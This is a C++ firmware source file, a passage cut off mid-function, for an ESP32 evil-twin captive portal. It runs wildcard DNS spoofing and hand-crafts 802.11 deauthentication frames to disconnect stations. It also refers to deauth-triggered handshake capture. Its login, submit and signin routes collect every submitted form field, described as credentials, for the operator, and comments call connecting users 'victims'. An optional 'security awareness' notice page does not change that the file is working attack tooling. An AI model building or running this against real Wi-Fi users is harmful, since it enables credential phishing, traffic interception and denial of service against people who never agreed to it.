#include "NrDebugLog.h"
#include "portal.h"
#include "sniffer.h"
#include "remote_handshake_capture.h"

#include <new>

#include <esp_wifi_ap_get_sta_list.h>
#include <esp_netif.h>
#include <esp_idf_version.h>

#include "storage_fs.h"

namespace {
constexpr const char* PORTAL_HTML_PATH = "/portal/index.html";
constexpr size_t PORTAL_HTML_MAX_BYTES = 24 * 1024;
constexpr size_t PORTAL_HTML_TAIL_ALLOWANCE = 64;
constexpr uint32_t DEAUTH_BURST_PAUSE_MS = 3000;
// Give the host time to subscribe to the PCAP stream after START_PORTAL
// returns before the first deauth/reconnect handshake can begin.
constexpr uint32_t DEAUTH_START_GRACE_MS = 1000;
constexpr uint32_t STATION_COUNT_POLL_INTERVAL_MS = 1000;
constexpr uint32_t PORTAL_AP_RESET_SETTLE_MS = 750;
constexpr uint32_t PORTAL_AP_RETRY_SETTLE_MS = 1000;
constexpr uint32_t PORTAL_AP_START_SETTLE_MS = 350;
constexpr uint8_t PORTAL_AP_START_ATTEMPTS = 3;
constexpr uint8_t PORTAL_RUNTIME_INIT_ATTEMPTS = 2;

bool ensurePortalDhcpStarted() {
    esp_netif_t* netif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
    if (!netif) return false;
    esp_netif_dhcp_status_t status = ESP_NETIF_DHCP_INIT;
    if (esp_netif_dhcps_get_status(netif, &status) == ESP_OK &&
        status == ESP_NETIF_DHCP_STARTED) {
        return true;
    }
    esp_netif_dhcps_stop(netif);
    delay(20);
    return esp_netif_dhcps_start(netif) == ESP_OK;
}

void addNoCacheHeaders(AsyncWebServerResponse* response) {
    if (!response) return;
    response->addHeader("Cache-Control", "no-store, no-cache, must-revalidate, max-age=0");
    response->addHeader("Pragma", "no-cache");
    response->addHeader("Expires", "0");
}

void copyBounded(char* dst, size_t capacity, const String& value) {
    if (!dst || capacity == 0) return;
    const size_t length = value.length() < capacity - 1 ? value.length() : capacity - 1;
    if (length > 0) memcpy(dst, value.c_str(), length);
    dst[length] = '\0';
}

bool isPortalAssetPath(const String& url) {
    // Unknown asset requests must not redirect back to the full portal page.
    // Captive-portal browsers often request CSS/JS/images in parallel; looping
    // every miss through "/" causes repeated full-page responses and can exhaust
    // the remaining contiguous heap on S3-class targets.
    static const char* kAssetSuffixes[] = {
        ".css", ".js", ".mjs", ".map", ".png", ".jpg", ".jpeg", ".gif",
        ".svg", ".ico", ".webp", ".woff", ".woff2", ".ttf", ".otf",
        ".mp4", ".webm", ".mp3", ".wav", ".json", ".xml",
    };
    String lower = url;
    lower.toLowerCase();
    for (const char* suffix : kAssetSuffixes) {
        if (lower.endsWith(suffix)) return true;
    }
    return lower == "/favicon.ico" || lower.indexOf("/assets/") >= 0;
}
}  // namespace

struct PortalManager::ApiCaptureState {
    static constexpr size_t kMaxEvents = 8;
    static constexpr size_t kMaxSubmissions = 8;

    struct Event {
        uint32_t id = 0;
        uint32_t timestamp = 0;
        char type[24] = {};
        char payload[384] = {};
        bool truncated = false;
    };

    struct Submission {
        uint32_t id = 0;
        uint32_t timestamp = 0;
        char payload[384] = {};
        bool truncated = false;
    };

    Event events[kMaxEvents] = {};
    uint8_t count = 0;
    uint8_t next = 0;
    uint32_t nextId = 1;

    // Submissions have their own ring so captive-portal probe/viewer traffic
    // cannot evict a credential submission before the operator reconnects.
    Submission submissions[kMaxSubmissions] = {};
    uint8_t submissionCount = 0;
    uint8_t submissionNext = 0;
    uint32_t nextSubmissionId = 1;
};

void PortalManager::begin(BridgeProtocol& proto) {
    _proto = &proto;

    // Keep boot memory free. The HTTP/DNS listener objects are created lazily
    // on the first portal start. The HTTP listener stays bound but is gated by
    // _running; the DNS listener is deleted on stop so port 53 truly closes.
    // Allocating them during every boot would leave the ESP32-S2 with almost
    // no heap and prevent normal USB commands from allocating JSON responses.
}

void PortalManager::setApiCaptureEnabled(bool enabled) {
    if (!enabled) {
        delete _apiCapture;
        _apiCapture = nullptr;
        _remoteUploadStorageHold = false;
        if (!_running) unmountPortalStorage();
        return;
    }
    if (!_apiCapture) {
        _apiCapture = new (std::nothrow) ApiCaptureState();
    }
    if (!_apiCapture) return;
    memset(_apiCapture, 0, sizeof(*_apiCapture));
    _apiCapture->nextId = 1;
}

void PortalManager::setRemoteUploadStorageHold(bool hold) {
    _remoteUploadStorageHold = hold;
    if (!hold && !_running) {
        unmountPortalStorage();
    }
}

void PortalManager::recordApiEvent(const char* type, const JsonDocument& event) {
    if (!_apiCapture || !type) return;

    auto& slot = _apiCapture->events[_apiCapture->next];
    slot.id = _apiCapture->nextId++;
    slot.timestamp = event["timestamp"] | static_cast<uint32_t>(millis());
    copyBounded(slot.type, sizeof(slot.type), String(type));
    // Serialize directly into the fixed event slot. The previous implementation
    // first allocated a temporary String for every event, which caused a large
    // transient heap spike when several portal clients submitted at once.
    const size_t required = measureJson(event);
    slot.truncated = required >= sizeof(slot.payload);
    serializeJson(event, slot.payload, sizeof(slot.payload));

    _apiCapture->next =
        static_cast<uint8_t>((_apiCapture->next + 1) % ApiCaptureState::kMaxEvents);
    if (_apiCapture->count < ApiCaptureState::kMaxEvents) {
        ++_apiCapture->count;
    }
}

void PortalManager::recordSubmission(const JsonDocument& event) {
    if (!_apiCapture) return;
    auto& slot = _apiCapture->submissions[_apiCapture->submissionNext];
    slot.id = _apiCapture->nextSubmissionId++;
    slot.timestamp = event["timestamp"] | static_cast<uint32_t>(millis());
    const size_t required = measureJson(event);
    slot.truncated = required >= sizeof(slot.payload);
    serializeJson(event, slot.payload, sizeof(slot.payload));
    _apiCapture->submissionNext = static_cast<uint8_t>(
        (_apiCapture->submissionNext + 1) % ApiCaptureState::kMaxSubmissions);
    if (_apiCapture->submissionCount < ApiCaptureState::kMaxSubmissions) {
        ++_apiCapture->submissionCount;
    }
}

void PortalManager::appendApiEvents(JsonArray& out, uint32_t since, size_t limit,
                                    uint32_t& lastId) const {
    lastId = since;
    if (!_apiCapture || _apiCapture->count == 0 || limit == 0) return;

    const size_t start = (_apiCapture->next + ApiCaptureState::kMaxEvents -
                          _apiCapture->count) % ApiCaptureState::kMaxEvents;
    size_t added = 0;
    for (size_t i = 0; i < _apiCapture->count; ++i) {
        const auto& event =
            _apiCapture->events[(start + i) % ApiCaptureState::kMaxEvents];
        if (event.id <= since) continue;
        if (added >= limit) break;
        lastId = event.id;
        JsonObject item = out.add<JsonObject>();
        item["id"] = event.id;
        item["type"] = event.type;
        item["timestamp"] = event.timestamp;
        item["payload_json"] = event.payload;
        item["truncated"] = event.truncated;
        ++added;
    }
}

void PortalManager::appendApiSubmissions(JsonArray& out, uint32_t since, size_t limit,
                                         uint32_t& lastId) const {
    lastId = since;
    if (!_apiCapture || _apiCapture->submissionCount == 0 || limit == 0) return;

    const size_t start =
        (_apiCapture->submissionNext + ApiCaptureState::kMaxSubmissions -
         _apiCapture->submissionCount) % ApiCaptureState::kMaxSubmissions;
    size_t added = 0;
    for (size_t i = 0; i < _apiCapture->submissionCount; ++i) {
        const auto& submission = _apiCapture->submissions[
            (start + i) % ApiCaptureState::kMaxSubmissions];
        if (submission.id <= since) continue;
        if (added >= limit) break;
        lastId = submission.id;
        JsonObject item = out.add<JsonObject>();
        item["id"] = submission.id;
        item["timestamp"] = submission.timestamp;
        item["payload_json"] = submission.payload;
        item["truncated"] = submission.truncated;
        ++added;
    }
}

uint32_t PortalManager::apiEventsLastId() const {
    if (!_apiCapture || _apiCapture->nextId == 0) return 0;
    return _apiCapture->nextId - 1;
}

uint32_t PortalManager::apiSubmissionsLastId() const {
    if (!_apiCapture || _apiCapture->nextSubmissionId == 0) return 0;
    return _apiCapture->nextSubmissionId - 1;
}

bool PortalManager::setupDNSSpoof() {
    if (_dnsServer) return true;
    _dnsServer = new DNSServer();
    if (!_dnsServer) return false;
    // Keep wildcard captive-portal answers positive. The default non-existent
    // domain code can make clients treat a portal probe as a hard DNS failure.
    _dnsServer->setErrorReplyCode(DNSReplyCode::NoError);
    const bool started = _dnsServer->start(53, "*", IPAddress(192, 168, 4, 1));
    if (!started) {
        delete _dnsServer;
        _dnsServer = nullptr;
        return false;
    }
    return true;
}

void PortalManager::teardownServerAndDns() {
    // DNSServer::stop() only disconnects its AsyncUDP socket; the bound UDP
    // pcb and receive callback remain active. Delete the object to fully
    // release port 53, then recreate it on the next start.
    if (_dnsServer) {
        delete _dnsServer;
        _dnsServer = nullptr;
        NRSUITE_DEBUG_PRINTLN("PORTAL: DNS listener released");
    }

    // Keep the AsyncWebServer object and listener alive. Re-binding port 80
    // immediately after AsyncWebServer::end() has proven unreliable on the
    // target hardware. Victim routes are gated on _running, so the persistent
    // listener returns only the stopped response when no portal is active.
}

AsyncWebServer* PortalManager::prepareSharedHttpServer() {
    if (_server) return _server;
    _server = new AsyncWebServer(80);
    if (!_server) return nullptr;
    setupRoutes();
    NRSUITE_DEBUG_PRINTLN("PORTAL: shared HTTP routes prepared");
    return _server;
}

bool PortalManager::startSharedHttpServer() {
    if (!_server) return false;
    if (_httpServerStarted) return true;
    _server->begin();
    _httpServerStarted = true;
    NRSUITE_DEBUG_PRINTLN("PORTAL: shared HTTP listener started on port 80");
    return true;
}

bool PortalManager::setupHttpServer(String* error) {
    if (!prepareSharedHttpServer()) {
        if (error) *error = "HTTP server allocation failed";
        return false;
    }
    if (!startSharedHttpServer()) {
        if (error) *error = "HTTP server start failed";
        return false;
    }
    return true;
}

bool PortalManager::rejectIfNotRunning(AsyncWebServerRequest* request) {
    if (_running) return false;
    AsyncWebServerResponse* response =
        request->beginResponse(503, "text/plain", "Portal stopped");
    addNoCacheHeaders(response);
    request->send(response);
    return true;
}

bool PortalManager::restoreIdleAp() {
    // Keep WIFI_IF_AP alive for TX-only modules without exposing the Arduino
    // default open "ESP_XXXXXX" SoftAP. The helper AP is hidden and protected.
    if (WiFi.getMode() != WIFI_MODE_APSTA) {
        WiFi.mode(WIFI_MODE_APSTA);
        delay(PORTAL_AP_RESET_SETTLE_MS);
    }

    char idleSsid[28]{};
    char idlePass[9]{};
    static const char kIdleChars[] =
        "ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz23456789";
    const uint32_t seed = esp_random();
    snprintf(idleSsid, sizeof(idleSsid), "NRSuite-Idle-%06x", seed & 0xffffff);
    for (size_t i = 0; i < 8; ++i) {
        idlePass[i] = kIdleChars[(seed >> ((i % 4) * 8)) % (sizeof(kIdleChars) - 1)];
    }
    idlePass[8] = '\0';

    const bool ok = WiFi.softAP(idleSsid, idlePass, 1, 1, 1);
    NRSUITE_DEBUG_PRINTF("PORTAL: hidden idle AP restore %s\n", ok ? "ok" : "failed");
    return ok;
}

void PortalManager::cleanupFailedStart() {
    _running = false;
    Sniffer::instance()->setDnsHijack(false);
    if (_snifferStarted) {
        Sniffer::instance()->stop();
        _snifferStarted = false;
    }
    Sniffer::instance()->releaseCaptureQueues();
    teardownServerAndDns();
    stopDeauthTask();
    if (_apStarted) {
        _apStarted = false;
        WiFi.softAPdisconnect(true);
        delay(PORTAL_AP_RESET_SETTLE_MS);
    }
    restoreIdleAp();
    if (_htmlFile) _htmlFile.close();
    unmountPortalStorage();
    NRSUITE_DEBUG_PRINTF("PORTAL: start failure cleanup complete, heap=%lu\n",
                  (unsigned long)ESP.getFreeHeap());
}

void PortalManager::resetVisitorState() {
    memset(_visitors, 0, sizeof(_visitors));
    _operatorRegistered = false;
    _operatorHasMac = false;
    memset(_operatorMac, 0, sizeof(_operatorMac));
    _operatorIp[0] = '\0';
    _lastVisitorKickCount = 0;
}

PortalManager::VisitorRecord* PortalManager::findVisitorByMac(const uint8_t mac[6]) {
    if (!mac) return nullptr;
    for (auto& visitor : _visitors) {
        if (visitor.firstSeenMs != 0 && portal_visitor::macEquals(visitor.mac, mac)) {
            return &visitor;
        }
    }
    return nullptr;
}

PortalManager::VisitorRecord* PortalManager::findVisitorByIp(const char* ipText) {
    if (!ipText || ipText[0] == '\0') return nullptr;
    for (auto& visitor : _visitors) {
        if (visitor.firstSeenMs != 0 && strcmp(visitor.ipText, ipText) == 0) {
            return &visitor;
        }
    }
    return nullptr;
}

PortalManager::VisitorRecord* PortalManager::ensureVisitor(const uint8_t mac[6],
                                                           const char* ipText) {
    if (!mac) return nullptr;
    VisitorRecord* existing = findVisitorByMac(mac);
    if (existing) {
        if (ipText && ipText[0] != '\0') {
            snprintf(existing->ipText, sizeof(existing->ipText), "%s", ipText);
        }
        return existing;
    }
    for (auto& visitor : _visitors) {
        if (visitor.firstSeenMs == 0) {
            visitor = VisitorRecord{};
            memcpy(visitor.mac, mac, sizeof(visitor.mac));
            portal_visitor::formatMac(mac, visitor.macText);
            if (ipText && ipText[0] != '\0') {
                snprintf(visitor.ipText, sizeof(visitor.ipText), "%s", ipText);
            }
            const uint32_t now = millis();
            visitor.firstSeenMs = now == 0 ? 1 : now;
            visitor.lastActivityMs = now;
            return &visitor;
        }
    }
    return nullptr;
}

bool PortalManager::resolveClientMac(AsyncWebServerRequest* request, uint8_t macOut[6]) {
    if (!request || !request->client() || !macOut) return false;
    const IPAddress requestIp = request->client()->remoteIP();
    wifi_sta_list_t staList{};
    wifi_sta_mac_ip_list_t macIpList{};
    if (esp_wifi_ap_get_sta_list(&staList) != ESP_OK ||
        esp_wifi_ap_get_sta_list_with_ip(&staList, &macIpList) != ESP_OK) {
        return false;
    }
    for (int i = 0; i < macIpList.num; ++i) {
        const IPAddress stationIp(macIpList.sta[i].ip.addr);
        if (stationIp == requestIp) {
            memcpy(macOut, macIpList.sta[i].mac, 6);
            return true;
        }
    }
    return false;
}

bool PortalManager::isOperatorMac(const uint8_t mac[6]) const {
    return _operatorHasMac && mac && portal_visitor::macEquals(_operatorMac, mac);
}

void PortalManager::touchVisitor(AsyncWebServerRequest* request, const char* requestType,
                                 bool submission) {
    if (!request || !request->client()) return;
    uint8_t mac[6] = {};
    if (!resolveClientMac(request, mac)) return;
    if (isOperatorMac(mac)) return;

    const String ip = request->client()->remoteIP().toString();
    if (_operatorRegistered && !_operatorHasMac && _operatorIp[0] != '\0' &&
        ip == _operatorIp) {
        return;
    }

    VisitorRecord* visitor = ensureVisitor(mac, ip.c_str());
    if (!visitor) return;
    const uint32_t now = millis();
    visitor->active = true;
    visitor->operatorDevice = false;
    visitor->kicked = false;
    visitor->lastActivityMs = now;
    visitor->requestCount = visitor->requestCount < 0xFFFF ? visitor->requestCount + 1 : 0xFFFF;
    if (submission) {
        visitor->hasSubmitted = true;
        visitor->lastSubmissionMs = now;
    }
    copyBounded(visitor->requestType, sizeof(visitor->requestType),
                String(requestType ? requestType : ""));
    const String userAgent = request->header("User-Agent");
    copyBounded(visitor->userAgent, sizeof(visitor->userAgent), userAgent);
}

void PortalManager::syncVisitorsFromAp(uint32_t nowMs) {
    wifi_sta_list_t staList{};
    wifi_sta_mac_ip_list_t macIpList{};
    if (esp_wifi_ap_get_sta_list(&staList) != ESP_OK ||
        esp_wifi_ap_get_sta_list_with_ip(&staList, &macIpList) != ESP_OK) {
        return;
    }

    for (auto& visitor : _visitors) {
        if (visitor.firstSeenMs != 0) visitor.active = false;
    }

    for (int i = 0; i < macIpList.num; ++i) {
        const uint8_t* mac = macIpList.sta[i].mac;
        const IPAddress stationIp(macIpList.sta[i].ip.addr);
        const String ip = stationIp.toString();

        if (isOperatorMac(mac) ||
            (_operatorRegistered && _operatorIp[0] != '\0' && ip == _operatorIp)) {
            VisitorRecord* existing = findVisitorByMac(mac);
            if (existing) {
                existing->operatorDevice = true;
                existing->active = false;
            }
            continue;
        }

        VisitorRecord* visitor = ensureVisitor(mac, ip.c_str());
        if (!visitor) continue;
        visitor->active = true;
        visitor->operatorDevice = false;
        if (visitor->lastActivityMs == 0) visitor->lastActivityMs = nowMs;
    }
}

void PortalManager::kickIdleVisitors(uint32_t nowMs) {
    if (_idleKickSeconds == 0) return;
    for (auto& visitor : _visitors) {
        if (visitor.firstSeenMs == 0 || !visitor.active || visitor.operatorDevice ||
            visitor.kicked || isOperatorMac(visitor.mac)) {
            continue;
        }
        if (portal_visitor::idleTimeoutElapsed(nowMs, visitor.lastActivityMs,
                                               _idleKickSeconds)) {
            deauthVisitor(visitor, "idle_timeout");
        }
    }
}

bool PortalManager::deauthVisitor(VisitorRecord& visitor, const char* reason,
                                  String* result) {
    if (!portal_visitor::isUnicastMac(visitor.mac)) {
        if (result) *result = "invalid_mac";
        return false;
    }

    uint8_t apMac[6] = {};
    if (esp_wifi_get_mac(WIFI_IF_AP, apMac) != ESP_OK) {
        if (result) *result = "deauth_failed";
        return false;
    }

    uint8_t frame[26] = {0xC0, 0x00, 0x00, 0x00};
    memcpy(frame + 4, visitor.mac, 6);   // destination station
    memcpy(frame + 10, apMac, 6);        // transmitter BSSID
    memcpy(frame + 16, apMac, 6);        // BSSID
    static uint16_t sequence = 0x0010;
    frame[22] = sequence & 0xFF;
    frame[23] = (sequence >> 8) & 0xFF;
    sequence = static_cast<uint16_t>(sequence + 0x0010);
    frame[24] = 0x07;                    // class 3 frame received from nonassociated STA
    frame[25] = 0x00;

    const bool sent = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), true) == ESP_OK;
    if (!sent) {
        if (result) *result = "deauth_failed";
        return false;
    }

    visitor.kicked = true;
    visitor.lastKickMs = millis();
    ++_lastVisitorKickCount;
    if (result) *result = "kicked";

    {
        JsonDocument event;
        event["type"] = "portal_client_kicked";
        event["mac"] = visitor.macText;
        event["ip"] = visitor.ipText;
        event["reason"] = reason ? reason : "manual";
        event["idle_ms"] = millis() - visitor.lastActivityMs;
        event["timestamp"] = millis();
        recordApiEvent("portal_client_kicked", event);
        if (_proto && !_apiCapture) _proto->sendEvent("portal_client_kicked", event);
    }
    return true;
}

bool PortalManager::registerOperatorFromRequest(AsyncWebServerRequest* request) {
    if (!request || !request->client()) return false;
    _operatorRegistered = true;
    const String ip = request->client()->remoteIP().toString();
    copyBounded(_operatorIp, sizeof(_operatorIp), ip);

    uint8_t mac[6] = {};
    if (resolveClientMac(request, mac)) {
        memcpy(_operatorMac, mac, 6);
        _operatorHasMac = true;
        VisitorRecord* existing = findVisitorByMac(mac);
        if (existing) {
            existing->operatorDevice = true;
            existing->active = false;
        }
    } else {
        VisitorRecord* existing = findVisitorByIp(ip.c_str());
        if (existing) {
            existing->operatorDevice = true;
            existing->active = false;
        }
    }
    return true;
}

bool PortalManager::kickVisitor(const char* macText, const char* reason, String& result) {
    uint8_t mac[6] = {};
    if (!portal_visitor::parseMac(macText, mac) ||
        !portal_visitor::isUnicastMac(mac)) {
        result = "invalid_mac";
        return false;
    }
    if (isOperatorMac(mac)) {
        result = "operator_protected";
        return false;
    }

    syncVisitorsFromAp(millis());
    VisitorRecord* visitor = findVisitorByMac(mac);
    if (!visitor || !visitor->active || visitor->operatorDevice) {
        result = "already_disconnected";
        return true;
    }
    return deauthVisitor(*visitor, reason ? reason : "manual", &result);
}

void PortalManager::appendVisitors(JsonArray& out) const {
    const uint32_t now = millis();
    for (const auto& visitor : _visitors) {
        if (visitor.firstSeenMs == 0 || visitor.operatorDevice) continue;
        JsonObject item = out.add<JsonObject>();
        item["mac"] = visitor.macText;
        item["ip"] = visitor.ipText;
        item["user_agent"] = visitor.userAgent;
        item["request_type"] = visitor.requestType;
        item["request_count"] = visitor.requestCount;
        item["active"] = visitor.active;
        item["has_submitted"] = visitor.hasSubmitted;
        item["kicked"] = visitor.kicked;
        item["last_activity_ms"] = visitor.lastActivityMs;
        item["idle_ms"] = now - visitor.lastActivityMs;
        item["last_kick_ms"] = visitor.lastKickMs;
    }
}

void PortalManager::appendVisitorStatus(JsonDocument& doc) const {
    uint16_t activeCount = 0;
    uint16_t totalCount = 0;
    uint32_t kickedCount = 0;
    for (const auto& visitor : _visitors) {
        if (visitor.firstSeenMs == 0 || visitor.operatorDevice) continue;
        ++totalCount;
        if (visitor.active) ++activeCount;
        if (visitor.kicked) ++kickedCount;
    }
    doc["idle_kick_seconds"] = _idleKickSeconds;
    doc["operator_registered"] = _operatorRegistered;
    doc["visitor_count"] = activeCount;
    doc["visitors_total"] = totalCount;
    doc["visitors_kicked"] = kickedCount;
}

void PortalManager::emitClientSeen(AsyncWebServerRequest* request, const char* requestType,
                                   bool submission) {
    if (!request || !request->client()) return;
    touchVisitor(request, requestType, submission);

    const String clientIp = request->client()->remoteIP().toString();
    String clientMac = "unknown";

    wifi_sta_list_t staList{};
    wifi_sta_mac_ip_list_t macIpList{};
    if (esp_wifi_ap_get_sta_list(&staList) == ESP_OK &&
        esp_wifi_ap_get_sta_list_with_ip(&staList, &macIpList) == ESP_OK) {
        const IPAddress requestIp = request->client()->remoteIP();
        for (int i = 0; i < macIpList.num; i++) {
            const IPAddress stationIp(macIpList.sta[i].ip.addr);
            if (stationIp == requestIp) {
                char mac[18];
                snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                         macIpList.sta[i].mac[0], macIpList.sta[i].mac[1],
                         macIpList.sta[i].mac[2], macIpList.sta[i].mac[3],
                         macIpList.sta[i].mac[4], macIpList.sta[i].mac[5]);
                clientMac = mac;
                break;
            }
        }
    }

    JsonDocument event;
    event["type"] = "portal_client_seen";
    event["ip"] = clientIp;
    event["mac"] = clientMac;
    event["user_agent"] = request->header("User-Agent");
    event["request_type"] = requestType;
    event["timestamp"] = millis();
    recordApiEvent("portal_client_seen", event);
    if (_proto && !_apiCapture) _proto->sendEvent("portal_client_seen", event);
}

bool PortalManager::emitCaptiveData(AsyncWebServerRequest* request,
                                    const char* requestType,
                                    bool ignoreAttemptArg) {
    if (!request) return false;
    if (request->args() == 0) return false;

    JsonDocument doc;
    doc["type"] = "captive_data";
    doc["ip"] = request->client()->remoteIP().toString();
    doc["user_agent"] = request->header("User-Agent");
    doc["request_type"] = requestType;
    doc["timestamp"] = millis();

    JsonObject data = doc["data"].to<JsonObject>();
    bool hasFields = false;
    const int params = request->args();
    for (int i = 0; i < params; i++) {
        const String argName = request->argName(i);
        if (argName.isEmpty()) continue;
        if (ignoreAttemptArg && argName.equalsIgnoreCase("attempt")) continue;
        data[argName] = request->arg(i);
        hasFields = true;
    }

    if (!hasFields) return false;
    recordSubmission(doc);
    if (_proto && !_apiCapture) _proto->sendEvent("captive_data", doc);
    return true;
}

String PortalManager::loadingPlaceholder() const {
    return
        "<!DOCTYPE html><html><head>"
        "<meta http-equiv='refresh' content='2'>"
        "<meta name='viewport' content='width=device-width, initial-scale=1'>"
        "<style>"
        "body{margin:0;height:100vh;display:flex;align-items:center;justify-content:center;"
        "background:#0d0d0f;font-family:sans-serif;color:#eee;flex-direction:column;}"
        ".spinner{width:48px;height:48px;border:4px solid #333;border-top-color:#4da6ff;"
        "border-radius:50%;animation:spin 0.8s linear infinite;margin-bottom:16px;}"
        "@keyframes spin{to{transform:rotate(360deg);}}"
        "p{opacity:0.7;font-size:14px;}"
        "</style></head><body>"
        "<div class='spinner'></div>"
        "<p>Connecting...</p>"
        "</body></html>";
}

String PortalManager::noticePage() const {
    return
        "<!DOCTYPE html><html><head>"
        "<meta name='viewport' content='width=device-width, initial-scale=1'>"
        "<style>"
        "body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;"
        "background:#0d0d0f;font-family:sans-serif;color:#eee;padding:24px;box-sizing:border-box;}"
        ".card{max-width:420px;text-align:center;}"
        "h1{font-size:18px;color:#4da6ff;margin-bottom:12px;}"
        "p{opacity:0.8;font-size:14px;line-height:1.5;}"
        "button{margin-top:20px;padding:10px 24px;background:#4da6ff;border:none;border-radius:6px;"
        "color:#0d0d0f;font-weight:bold;font-size:14px;cursor:pointer;}"
        "</style></head><body>"
        "<div class='card'>"
        "<h1>Security Awareness Test</h1>"
        "<p>You connected to a Wi-Fi network set up as part of an authorized security "
        "assessment. No credentials or personal data are stored by this test.</p>"
        "<p>In a real attack, a network like this could be used to intercept your traffic "
        "or steal login credentials. Always verify network names before connecting.</p>"
        "<a href='/continue'><button>Continue</button></a>"
        "</div></body></html>";
}

bool PortalManager::mountPortalStorage() {
    StorageGuard guard;
    if (!guard.locked()) return false;
    if (_storageMounted) {
        if (StorageFs::instance().mounted()) return true;
        // The lease owner believed it held storage, but the mount disappeared.
        // Drop the stale bookkeeping and reacquire through the shared owner.
        _storageMounted = false;
    }
    _storageMounted = StorageFs::instance().begin(true);
    if (!_storageMounted) {
        NRSUITE_DEBUG_PRINTF("PORTAL: storage mount failed: %s (%d)\n",
                             StorageFs::instance().lastError(),
                             StorageFs::instance().lastNativeError());
        return false;
    }
    StorageFs::instance().fs().mkdir("/portal");
    return true;
}

void PortalManager::unmountPortalStorage() {
    StorageGuard guard;
    if (!guard.locked()) return;
    if (_htmlFile) _htmlFile.close();
    if (_storageMounted) {
        // end() keeps the lease and mount alive if native unmount fails. Never
        // clear _storageMounted in that case: that divergence was the source
        // of later resetHtml() mount failures.
        if (StorageFs::instance().end()) {
            _storageMounted = false;
        } else {
            NRSUITE_DEBUG_PRINTF("PORTAL: storage unmount failed: %s (%d)\n",
                                 StorageFs::instance().lastError(),
                                 StorageFs::instance().lastNativeError());
        }
    }
}

void PortalManager::sendPortalContent(AsyncWebServerRequest* request) {
    if (rejectIfNotRunning(request)) return;
    if (_htmlComplete && _htmlLen > 0 && StorageFs::instance().fs().exists(PORTAL_HTML_PATH)) {
        AsyncWebServerResponse* resp = request->beginResponse(
            StorageFs::instance().fs(),
            PORTAL_HTML_PATH,
            "text/html"
        );
        if (resp) {
            // AsyncFileResponse supplies the exact file Content-Length. Adding a
            // second Content-Length header can produce white/stalled pages in
            // some captive-portal browsers.
            addNoCacheHeaders(resp);
            request->send(resp);
        } else {
            NRSUITE_DEBUG_PRINTLN("PORTAL: uploaded HTML response allocation failed");
            AsyncWebServerResponse* fallback =
                request->beginResponse(200, "text/html", loadingPlaceholder());
            addNoCacheHeaders(fallback);
            request->send(fallback);
        }
    } else {
        NRSUITE_DEBUG_PRINTF(
            "PORTAL: serving placeholder complete=%s len=%u exists=%s\n",
            _htmlComplete ? "yes" : "no",
            (unsigned)_htmlLen,
            (_storageMounted && StorageFs::instance().mounted() && StorageFs::instance().fs().exists(PORTAL_HTML_PATH)) ? "yes" : "no"
        );
        AsyncWebServerResponse* resp = request->beginResponse(200, "text/html", loadingPlaceholder());
        addNoCacheHeaders(resp);
        request->send(resp);
    }
}

void PortalManager::sendLandingResponse(AsyncWebServerRequest* request) {
    if (rejectIfNotRunning(request)) return;
    if (_showNotice) {
        AsyncWebServerResponse* response = request->beginResponse(200, "text/html", noticePage());
        addNoCacheHeaders(response);
        request->send(response);
    } else {
        sendPortalContent(request);
    }
}

void PortalManager::setupRoutes() {
    _server->on("/", HTTP_GET, [this](AsyncWebServerRequest* request) {
        if (rejectIfNotRunning(request)) return;
        emitClientSeen(request, "GET /");
        // Some captive portal templates submit credential fields as GET query
        // parameters instead of POSTing to /login.
        emitCaptiveData(request, "GET /", true);
        JsonDocument ev;
        ev["type"]      = "portal_viewed";
        ev["client_ip"] = request->client()->remoteIP().toString();
        ev["timestamp"] = millis();
        recordApiEvent("portal_viewed", ev);
        if (_proto && !_apiCapture) _proto->sendEvent("portal_viewed", ev);

        sendLandingResponse(request);
    });

    _server->on("/continue", HTTP_GET, [this](AsyncWebServerRequest* request) {
        if (rejectIfNotRunning(request)) return;
        emitClientSeen(request, "GET /continue");
        emitCaptiveData(request, "GET /continue", true);
        sendPortalContent(request);
    });

    auto handleCaptiveSubmission = [this](AsyncWebServerRequest* request,
                                          const char* requestType) {
        if (rejectIfNotRunning(request)) return;
        emitClientSeen(request, requestType, true);
        emitCaptiveData(request, requestType);

        // Redirect back
        _loginAttempts = min(_loginAttempts + 1, 10);

        String redirect_html =
            "<script>setTimeout(() => window.location='/?attempt=" +
            String(_loginAttempts) + "', 800);</script>";

        AsyncWebServerResponse* response = request->beginResponse(200, "text/html", redirect_html);
        addNoCacheHeaders(response);
        request->send(response);
    };

    _server->on("/login", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /login");
    });
    _server->on("/login", HTTP_GET, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "GET /login");
    });

    // A small set of common custom-template form actions. This intentionally
    // avoids a catch-all POST handler while covering the routes used by most
    // captive-portal templates.
    _server->on("/", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /");
    });
    _server->on("/submit", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /submit");
    });
    _server->on("/connect", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /connect");
    });
    _server->on("/signin", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /signin");
    });
    _server->on("/auth", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /auth");
    });
    _server->on("/authorize", HTTP_POST, [handleCaptiveSubmission](AsyncWebServerRequest* request) {
        handleCaptiveSubmission(request, "POST /authorize");
    });

    _server->onNotFound([this](AsyncWebServerRequest* request) {
        // API and captive portal now share one listener on port 80. Unknown
        // API paths must stay JSON and must never be redirected into the
        // victim portal flow.
        if (request && request->url().startsWith("/api/")) {
            JsonDocument doc;
            doc["ok"] = false;
            doc["error"] = "not_found";
            doc["path"] = request->url();
            String json;
            serializeJson(doc, json);
            AsyncWebServerResponse* response = request->beginResponse(
                404, "application/json", json);
            addNoCacheHeaders(response);
            request->send(response);
            return;
        }
        if (rejectIfNotRunning(request)) return;
        const String path = request->url();
        if (isPortalAssetPath(path)) {
            NRSUITE_DEBUG_PRINTF(
